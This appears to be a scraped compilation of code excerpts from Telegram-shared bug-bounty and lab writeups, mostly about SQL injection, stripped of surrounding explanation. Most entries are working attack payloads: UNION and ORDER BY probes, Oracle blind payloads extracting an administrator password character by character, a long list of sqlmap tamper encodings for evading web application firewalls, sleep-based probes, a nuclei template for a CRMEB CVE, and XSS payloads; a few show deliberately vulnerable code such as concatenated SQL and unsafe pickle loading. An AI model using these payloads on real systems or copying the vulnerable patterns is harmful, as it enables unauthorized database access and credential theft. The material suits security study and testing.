## 136. Hello guys, today I will talk about how I’ve found a blind boolean-based SQL-injection, by manipulating url,
- Source: `telegram writeups (verbatim excerpts)`

```
SELECT * FROM users where userID='76541'
```

## 137. Hello guys, today I will talk about how I’ve found a blind boolean-based SQL-injection, by manipulating url,
- Source: `telegram writeups (verbatim excerpts)`

```
payload: 76541' ORDER BY 38 #
payload url-encoded: 76541'%20ORDER%20BY%2038%20%23
full payload: x.com/76541'%20ORDER%20BY%2038%20%23
```

## 138. Hello guys, today I will talk about how I’ve found a blind boolean-based SQL-injection, by manipulating url,
- Source: `telegram writeups (verbatim excerpts)`

```
<script>window.location="/";</script>
```

## 139. Hello guys, today I will talk about how I’ve found a blind boolean-based SQL-injection, by manipulating url,
- Source: `telegram writeups (verbatim excerpts)`

```
full payload: x.com/76541'%20UNION%20SELECT%201,1,1,1,1,1,1,1,1,1,1,1,1,1,1,1,1,1,1,1,1,1,1,1,1,1,1,1,1,1,1,1,1,1,1,1,1,1%20%23
```

## 140. SQL Injection vulnerability in CRMEB v.5.2.2 — $$$$ Bounty
- Source: `telegram writeups (verbatim excerpts)`

```
id: CVE-2024-36837
info:
  name: CRMEB v.5.2.2 - SQL Injection
  author: DhiyaneshDk
  severity: high
  description: |
    SQL Injection vulnerability in CRMEB v.5.2.2 allows a remote attacker to obtain sensitive information via the getProductList function in the ProductController.php file.
  reference:
    - https://github.com/phtcloud-dev/CVE-2024-36837
    - https://nvd.nist.gov/vuln/detail/CVE-2024-36837
  metadata:
    verified: true
    max-request: 1
    fofa-query: title="CRMEB"
  tags: cve,cve2024,crmeb,sqli
variables:
  num: "{{rand_int(9000000, 9999999)}}"
http:
  - method: GET
    path:
      …
```

## 141. 1.8 Lab
- Source: `telegram writeups (verbatim excerpts)`

```
TrackingId=xyz'||(SELECT '')||'
```

## 142. 1.8 Lab
- Source: `telegram writeups (verbatim excerpts)`

```
TrackingId=xyz'||(SELECT '' FROM dual)||'
```

## 143. 1.8 Lab
- Source: `telegram writeups (verbatim excerpts)`

```
TrackingId=xyz'||(SELECT '' FROM not-a-real-table)||'
```

## 144. 1.8 Lab
- Source: `telegram writeups (verbatim excerpts)`

```
TrackingId=xyz'||(SELECT '' FROM users WHERE ROWNUM = 1)||'
```

## 145. 1.8 Lab
- Source: `telegram writeups (verbatim excerpts)`

```
TrackingId=xyz'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'
```

## 146. 1.8 Lab
- Source: `telegram writeups (verbatim excerpts)`

```
TrackingId=xyz'||(SELECT CASE WHEN (1=2) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'
```

## 147. 1.8 Lab
- Source: `telegram writeups (verbatim excerpts)`

```
TrackingId=xyz'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

## 148. 1.8 Lab
- Source: `telegram writeups (verbatim excerpts)`

```
TrackingId=xyz'||(SELECT CASE WHEN LENGTH(password)>1 THEN to_char(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

## 149. 1.8 Lab
- Source: `telegram writeups (verbatim excerpts)`

```
TrackingId=xyz'||(SELECT CASE WHEN LENGTH(password)>2 THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

## 150. 1.8 Lab
- Source: `telegram writeups (verbatim excerpts)`

```
TrackingId=xyz'||(SELECT CASE WHEN LENGTH(password)>3 THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

## 151. 1.8 Lab
- Source: `telegram writeups (verbatim excerpts)`

```
TrackingId=xyz'||(SELECT CASE WHEN SUBSTR(password,1,1)='a' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

## 152. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
GET /delete.php?id=1%20AND%209134=5770 HTTP/1.1
Cache-control: no-cache
User-agent: sqlmap/1.6.4#stable (https://sqlmap.org)
Host: example.com
Accept: */*
Accept-encoding: gzip,deflate
Connection: close
```

## 153. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
GET /delete.php?id=1/**/AND/**/9134=5770 HTTP/1.1
Cache-control: no-cache
User-agent: sqlmap/1.6.4#stable (https://sqlmap.org)
Host: example.com
Accept: */*
Accept-encoding: gzip,deflate
Connection: close
```

## 154. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
1 UNION ALL SELECT
-- After using the tamper
1e0UNION ALL SELECT
```

## 155. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
1 AND '1'='1
-- After using the tamper
1 AND %EF%BC%871%EF%BC%87=%EF%BC%871
```

## 156. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
1 AND '1'='1
-- After using the tamper
1 AND %00%271%00%27=%00%271
```

## 157. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
1 AND 1=1
-- After using the tamper
1 AND 1=1%00
```

## 158. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
1' AND SLEEP(5)#
-- After using the tamper
MScgQU5EIFNMRUVQKDUpIw==
```

## 159. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
1 AND A = B--
-- After using the tamper
1 AND A BETWEEN B AND B--
```

## 160. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
1 UNION ALL SELECT NULL, NULL, NULL
-- After using the tamper
1 UNION ALL SELECT binary NULL, binary NULL, binary NULL
```

## 161. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
SELECT id FROM users WHERE id = 1
-- After using the tamper
SELECT%09id FROM%09users WHERE%09id LIKE 1
```

## 162. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
SELECT FIELD FROM TABLE
-- After using the tamper
%2553%2545%254C%2545%2543%2554%2520%2546%2549%2545%254C%2544%2520%2546%2552%254F%254D%2520%2554%2541%2542%254C%2545
```

## 163. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
SELECT FIELD FROM TABLE
-- After using the tamper
%53%45%4C%45%43%54%20%46%49%45%4C%44%20%46%52%4F%4D%20%54%41%42%4C%45
```

## 164. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
SELECT FIELD FROM TABLE
-- After using the tamper
%u0053%u0045%u004C%u0045%u0043%u0054%u0020%u0046%u0049%u0045%u004C%u0044%u0020%u0046%u0052%u004F%u004D%u0020%u0054%u0041%u0042%u004C%u0045
```

## 165. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
SELECT FIELD FROM TABLE
-- After using the tamper
\\\\u0053\\\\u0045\\\\u004C\\\\u0045\\\\u0043\\\\u0054\\\\u0020\\\\u0046\\\\u0049\\\\u0045\\\\u004C\\\\u0044\\\\u0020\\\\u0046\\\\u0052\\\\u004F\\\\u004D\\\\u0020\\\\u0054\\\\u0041\\\\u0042\\\\u004C\\\\u0045
```

## 166. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
LIMIT 2, 3
-- After using the tamper
LIMIT 3 OFFSET 2
```

## 167. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
MID(VERSION(), 1, 1)
-- After using the tamper
MID(VERSION() FROM 1 FOR 1)
```

## 168. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
SELECT ABS(1)
-- After using the tamper
SELECT ABS/**/(1)
```

## 169. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
CONCAT(1,2)
-- After using the tamper
CONCAT_WS(MID(CHAR(0),0,0),1,2)
```

## 170. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
1' AND SLEEP(5)#
-- After using the tamper
1' AND SLEEP(5)#
```

## 171. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
1 UNION ALL SELECT
-- After using the tamper
1DUNION ALL SELECT
```

## 172. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
SELECT * FROM users WHERE id=1
-- After using the tamper
SELECT * FROM users WHERE id LIKE 1
```

## 173. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
SELECT * FROM users WHERE id=1
-- After using the tamper
SELECT * FROM users WHERE id RLIKE 1
```

## 174. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
1" AND SLEEP(5)#
1' AND SLEEP(5)#
-- After using the tamper
1\\" AND SLEEP(5)#
1\\' AND SLEEP(5)#
```

## 175. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
1 AND A > B
-- After using the tamper
1 AND GREATEST(A,B+1)=A
```

## 176. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
' UNION ALL SELECT
-- After using the tamper
'/*!0UNION/*!0ALL/*!0SELECT
```

## 177. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
SELECT 0xdeadbeef
-- After using the tamper
SELECT CONCAT(CHAR(222),CHAR(173),CHAR(190),CHAR(239))
```

## 178. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
1' AND SLEEP(5)#
-- After using the tamper
1' AND SLEEP(5)#
```

## 179. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
1' AND SLEEP(5)#
-- After using the tamper
1' AND SLEEP(5)#
```

## 180. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
IF(1, 2, 3)
-- After using the tamper
CASE WHEN (1) THEN (2) ELSE (3) END
```

## 181. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
IFNULL(1, 2)
-- After using the tamper
CASE WHEN ISNULL(1) THEN (2) ELSE (1) END
```

## 182. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
IFNULL(1, 2)
-- After using the tamper
IF(ISNULL(1),2,1)
```

## 183. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
SELECT table_name FROM INFORMATION_SCHEMA.TABLES
-- After using the tamper
SELECT table_name FROM INFORMATION_SCHEMA/**/.TABLES
```

## 184. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
1 AND A > B
-- After using the tamper
1 AND LEAST(A,B+1)=B+1
```

## 185. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
INSERT INTO
-- After using the tamper
insert into
```

## 186. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
1 AND 2>1
-- After using the tamper
34=&Xe=&90=&Ni=&rW=&lc=&te=&T4=&zO=&NY=&B4=&hM=&X2=&pU=&D8=&hm=&p0=&7y=&18=&RK=&Xi=&5M=&vM=&hO=&bg=&5c=&b8=&dE=&7I=&5I=&90=&R2=&BK=&bY=&p4=&lu=&po=&Vq=&bY=&3c=&ps=&Xu=&lK=&3Q=&7s=&pq=&1E=&rM=&FG=&vG=&Xy=&tQ=&lm=&rO=&pO=&rO=&1M=&vy=&La=&xW=&f8=&du=&94=&vE=&9q=&bE=&lQ=&JS=&NQ=&fE=&RO=&FI=&zm=&5A=&lE=&DK=&x8=&RQ=&Xw=&LY=&5S=&zi=&Js=&la=&3I=&r8=&re=&Xe=&5A=&3w=&vs=&zQ=&1Q=&HW=&Bw=&Xk=&LU=&Lk=&1E=&Nw=&pm=&ns=&zO=&xq=&7k=&v4=&F6=&Pi=&vo=&zY=&vk=&3w=&tU=&nW=&TG=&NM=&9U=&p4=&9A=&T8=&Xu=&xa=&Jk=&nq=&La=&lo=&zW=&xS=&v0=&Z4=&vi=&Pu=&jK=&DE=&72=&fU=&DW=&1g=&RU=&Hi=&li=&R8=&dC=&nI=&9A=&tq=&1w=&7u=&rg=&pa=&7c=&zk=&rO=&xy=&ZA=&1K=&ha=&tE=&RC=&3m=&r2=&Vc=&B6=&9A=&Pk=&Pi=&zy=&lI=&pu=&re=&vS=&zk=&RE=&xS=&Fs=&x8=&Fe=&rk=&Fi=&Tm=&fA=&Zu=&DS=&No=&lm=&lu=&li=&jC=&Do=&Tw=&xo=&zQ=&nO=&ng=&nC=&PS=&fU=&Lc=&Za=&Ta=&1y=&lw=&pA=&ZW=&nw=&pM=&pa=&Rk=&lE=&5c=&T4=&Vs=&7W=&Jm=&xG=&nC=&Js=&xM=&Rg=&zC=&Dq=&VA=&Vy=&9o=&7o=&Fk=&Ta=&Fq=&9y=&vq=&rW=&X4=&1W=&hI=&nA=&hs=&He=&No=&vy=&9C=&ZU=&t6=&1U=&1Q=&Do=&bk=&7G=&nA=&VE=&F0=&BO=&l2=&BO=&7o=&zq=&B4=&fA=&lI=&Xy=&Ji=&lk=&7M=&JG=&Be=&ts=&36=&tW=&fG=&T4=&vM=&hG=&tO=&VO=&9m=&Rm=&LA=&5K=&FY=&HW=&7Q=&t0=&3I=&Du=&Xc=&BS=&N0=&x4=&fq=&jI=&Ze=&TQ=&5i=&T2=&FQ=&VI=&Te=&Hq=&fw=&LI=&Xq=&LC=&B0=&h6=&TY=&HG=&Hw=&dK=&ru=&3k=&JQ=&5g=&9s=&HQ=&vY=&1S=&ta=&bq=&1u=&9i=&DM=&DA=&TG=&vQ=&Nu=&RK=&da=&56=&nm=&vE=&Fg=&jY=&t0=&DG=&9o=&PE=&da=&D4=&VE=&po=&nm=&lW=&X0=&BY=&NK=&pY=&5Q=&jw=&r0=&FM=&lU=&da=&ls=&Lg=&D8=&B8=&FW=&3M=&zy=&ho=&Dc=&HW=&7E=&bM=&Re=&jk=&Xe=&JC=&vs=&Ny=&D4=&fA=&DM=&1o=&9w=&3C=&Rw=&Vc=&Ro=&PK=&rw=&Re=&54=&xK=&VK=&1O=&1U=&vg=&Ls=&xq=&NA=&zU=&di=&BS=&pK=&bW=&Vq=&BC=&l6=&34=&PE=&JG=&TA=&NU=&hi=&T0=&Rs=&fw=&FQ=&NQ=&Dq=&Dm=&1w=&PC=&j2=&r6=&re=&t2=&Ry=&h2=&9m=&nw=&X4=&vI=&rY=&1K=&7m=&7g=&J8=&Pm=&RO=&7A=&fO=&1w=&1g=&7U=&7Y=&hQ=&FC=&vu=&Lw=&5I=&t0=&Na=&vk=&Te=&5S=&ZM=&Xs=&Vg=&tE=&J2=&Ts=&Dm=&Ry=&FC=&7i=&h8=&3y=&zk=&5G=&NC=&Pq=&ds=&zK=&d8=&zU=&1a=&d8=&Js=&nk=&TQ=&tC=&n8=&Hc=&Ru=&H0=&Bo=&XE=&Jm=&xK=&r2=&Fu=&FO=&NO=&7g=&PC=&Bq=&3O=&FQ=&1o=&5G=&zS=&Ps=&j0=&b0=&RM=&DQ=&RQ=&zY=&nk=&1 AND 2>1
```

## 187. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
1 UNION ALL SELECT
-- After using the tamper
1-.1UNION ALL SELECT
```

## 188. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
1 AND 2>1--
-- After using the tamper
1 /*!30963AND 2>1*/--
```

## 189. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
1 AND 2>1--
-- After using the tamper
1 /*!00000AND 2>1*/--
```

## 190. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
'1 UNION SELECT foobar
-- After using the tamper
'1     UNION     SELECT      foobar
```

## 191. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
ORD('97')
-- After using the tamper
ASCII('97')
```

## 192. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
SELECT FIELD FROM TABLE WHERE 2>1
-- After using the tamper
SELECT%C0%A0FIELD%C0%A0FROM%C0%A0TABLE%C0%A0WHERE%C0%A02%C0%BE1
```

## 193. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
SELECT FIELD FROM TABLE WHERE 2>1
-- After using the tamper
%C1%93%C1%85%C1%8C%C1%85%C1%83%C1%94%C0%A0%C1%86%C1%89%C1%85%C1%8C%C1%84%C0%A0%C1%86%C1%92%C1%8F%C1%8D%C0%A0%C1%94%C1%81%C1%82%C1%8C%C1%85%C0%A0%C1%97%C1%88%C1%85%C1%92%C1%85%C0%A0%C0%B2%C0%BE%C0%B1
```

## 194. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
SELECT FIELD FROM TABLE
-- After using the tamper
%S%E%L%E%C%T %F%I%E%L%D %F%R%O%M %T%A%B%L%E
```

## 195. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
SELECT CHAR(113)+CHAR(114)+CHAR(115) FROM DUAL
-- After using the tamper
SELECT CONCAT(CHAR(113),CHAR(114),CHAR(115)) FROM DUAL
```

## 196. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
SELECT CHAR(113)+CHAR(114)+CHAR(115) FROM DUAL
-- After using the tamper
SELECT {fn CONCAT({fn CONCAT(CHAR(113),CHAR(114))},CHAR(115))} FROM DUAL
```

## 197. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
INSERT INTO
-- After using the tamper
iNSeRt IntO
```

## 198. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
INSERT INTO
-- After using the tamper
I/**/NSE/**/RT INT/**/O
```

## 199. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
SELECT id FROM testdb.users
-- After using the tamper
SELECT id FROM testdb 9.e.users
```

## 200. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
1 AND ORD(MID((CURRENT_USER()),7,1))>1
-- After using the tamper
1 AND ORD 1.e(MID((CURRENT_USER 1.e( 1.e) 1.e) 1.e,7 1.e,1 1.e) 1.e)>1
```

## 201. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
SLEEP(5)
-- After using the tamper
GET_LOCK('xxxx',5)
```

## 202. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
1 AND 9227=9227--
-- After using the tamper
1 AND 9227=9227-- sp_password
```

## 203. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
SELECT passwords FROM users
-- After using the tamper
SELECT/**/passwords/**/FROM/**/users
```

## 204. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
1 AND 9227=9227
-- After using the tamper
1--upgPydUzKpMX%0AAND--RcDKhIr%0A9227=9227
```

## 205. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
1 AND 9227=9227
-- After using the tamper
1%23upgPydUzKpMX%0AAND%23RcDKhIr%0A9227=9227
```

## 206. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
SELECT passwords FROM users
-- After using the tamper
SELECT/**_**/passwords/**_**/FROM/**_**/users
```

## 207. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
1 AND 9227=9227
-- After using the tamper
1%23RcDKhIr%0AAND%23upgPydUzKpMX%0A%23lgbaxYjWJ%0A9227=9227
```

## 208. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
SELECT id FROM users
-- After using the tamper
SELECT%0Did%0DFROM%04users
```

## 209. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
1 AND 9227=9227
-- After using the tamper
1%23%0AAND%23%0A9227=9227
```

## 210. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
SELECT id FROM users
-- After using the tamper
SELECT%A0id%0CFROM%0Dusers
```

## 211. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
1 AND 9227=9227
-- After using the tamper
1--%0AAND--%0A9227=9227
```

## 212. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
SELECT id FROM users
-- After using the tamper
SELECT+id+FROM+users
```

## 213. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
SELECT id FROM users
-- After using the tamper
SELECT%0Did%0CFROM%0Ausers
```

## 214. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
SUBSTRING((SELECT usename FROM pg_user)::text FROM 1 FOR 1)
-- After using the tamper
LEFT((SELECT usename FROM pg_user)::text,1)
```

## 215. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
1 AND '1'='1
-- After using the tamper
1 && '1'='1
```

## 216. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
1' UNION ALL SELECT
-- After using the tamper
1' UNION SELECT
```

## 217. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
1' AND 1=1
-- After using the tamper
1%bf%27-- -
```

## 218. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
insert into
-- After using the tamper
INSERT INTO
```

## 219. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
X-Forwarded-For: 184.189.250.0
X-Originating-IP: 127.0.0.1
```

## 220. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
1 UNION ALL SELECT
-- After using the tamper
1/*!UNION*//*!ALL*//*!SELECT
```

## 221. Tips and Tricks for Effective SQL Injection Testing using SQLMap Tamper Scripts
- Source: `telegram writeups (verbatim excerpts)`

```
-- First payload
1 UNION ALL SELECT
-- After using the tamper
1/*!UNION*//*!ALL*//*!SELECT
```

## 222. Manual vs automatic testing for SQL injection
- Source: `telegram writeups (verbatim excerpts)`

```
' UNION SELECT 1 #
' UNION SELECT 1,2 #
' UNION SELECT 1,2,3 #
' UNION SELECT 1,2,3,4,... #
```

## 223. Blind SQL injection with a little WAF
- Source: `telegram writeups (verbatim excerpts)`

```
POST /login HTTP/2
Host: example.com
...
{
  "id":"TEST123456",
  "password":"<ENCRYPTED-PASSWORD>"
}
```

## 224. Blind SQL injection with a little WAF
- Source: `telegram writeups (verbatim excerpts)`

```
# Initial Payload
kair0s3' ==> Server Error Message
# Attempting to sanity check for SQL injection
kair0s3' # ==> Server Error Message
kair0s3' -- - ==> No Error message
# Narrowing down the SQL server used
kair0s3' || '123 ==> Server Error Message
kair0s3' + '123 ==> No Error Message
```

## 225. Sql injection using Parameters (P-DB-b-1)
- Source: `telegram writeups (verbatim excerpts)`

```
async function get_comment(req, res) {
  try {
    let comment_id = req.query.id;
    
    // Validate comment_id to ensure it is a non-empty string or a positive integer
    if (!comment_id || isNaN(comment_id) || parseInt(comment_id) <= 0) {
      res.status(400).send('Invalid comment ID');
      return;
    }
    
    // Use parameterized query to prevent SQL injection
    let sql_query = "SELECT * FROM comments WHERE id = ?";
    let comment = await db.execute_query(sql_query, [comment_id]);
    
    // Check if comment exists
    if (comment.length === 0) {
      res.status(404).send('Comment not found');
      return…
```

## 226. Test website for SQL injection vulnerabilities using Python
- Source: `telegram writeups (verbatim excerpts)`

```
import requests
# Specify the base URL of your website
base_url = 'https://www.example.com'
# Specify the vulnerable parameter to test…
```

## 227. Stealing from scammers using SQL Injection | Ethical Hacking Payback — Part 1
- Source: `telegram writeups (verbatim excerpts)`

```
" or sleep(10);--
' or sleep(10);--
```

## 228. Dollars and Detectives
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/firebase-config-upload HTTP/1.1
Host: redacted.com
Cookie: [Your_Cookies_Here]
Content-Type: multipart/form-data; boundary=---------------------------[BOUNDARY]
-----------------------------[BOUNDARY]
Content-Disposition: form-data; name="data"
{"anydatahere":"anyvaluehere"}
-----------------------------[BOUNDARY]
Content-Disposition: form-data; name="appId"
123456
-----------------------------[BOUNDARY]
Content-Disposition: form-data; name="filetype"
json
-----------------------------[BOUNDARY]--
```

## 229. Dollars and Detectives
- Source: `telegram writeups (verbatim excerpts)`

```
HTTP/1.1 200 OK
Server: [Server]
Content-Type: text/html
Content-Length: [Length]
Connection: keep-alive
[Additional-Headers-Here]
{
  "status": "success",
  "message": "Upload successful!",
  "appId": "<svg/onload=alert(document.domain)>"
}
```

## 230. Dollars and Detectives
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/firebase-config-upload HTTP/1.1
Host: redacted.com
Cookie: [Your_Cookies_Here]
Content-Length: 
Content-Type: application/x-www-form-urlencoded
data=%7B%22data%22%3A%22value%22%7D&appId=%3Csvg%2Fonload%3Dalert()%3E&filetype=json
```

## 231. Enhancing Bug Bounty Hunting and Web App Pentesting with mitmproxy and Burp suite
- Source: `telegram writeups (verbatim excerpts)`

```
from mitmproxy import http
def request(flow: http.HTTPFlow) -> None:
    flow.request.headers["User-Agent"] = "Intigriti-<username>- Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/90.0.4430.212 Safari/537.36"
    flow.request.headers["X-Intigriti-Username"] = "<username>"
```

## 232. How to Earn $50k Finding Critical Vulnerabilities in Bug Bounty
- Source: `telegram writeups (verbatim excerpts)`

```
-- Example of a malicious SQL query
SELECT * FROM users WHERE username = 'admin' OR 1=1--' AND password = 'anything'
```

## 233. Bug Bounty Hunting
- Source: `telegram writeups (verbatim excerpts)`

```
GET /api/users/1
Response:
{
  "id": 1,
  "username": "admin",
  "password": "$2y$10$H0uJ7...",
  "email": "admin@example.com"
}
```

## 234. Bug Bounty Hunting
- Source: `telegram writeups (verbatim excerpts)`

```
user_input = request.GET['username']
sql_query = "SELECT * FROM users WHERE username = '" + user_input + "'"
```

## 235. Bug Bounty Hunting
- Source: `telegram writeups (verbatim excerpts)`

```
sql_query = "SELECT * FROM users WHERE username = ?"
cursor.execute(sql_query, (user_input,))
```

## 236. Bug Bounty Hunting
- Source: `telegram writeups (verbatim excerpts)`

```
import pickle
user_data = request.GET['data']
obj = pickle.loads(user_data)  # Dangerous!
```

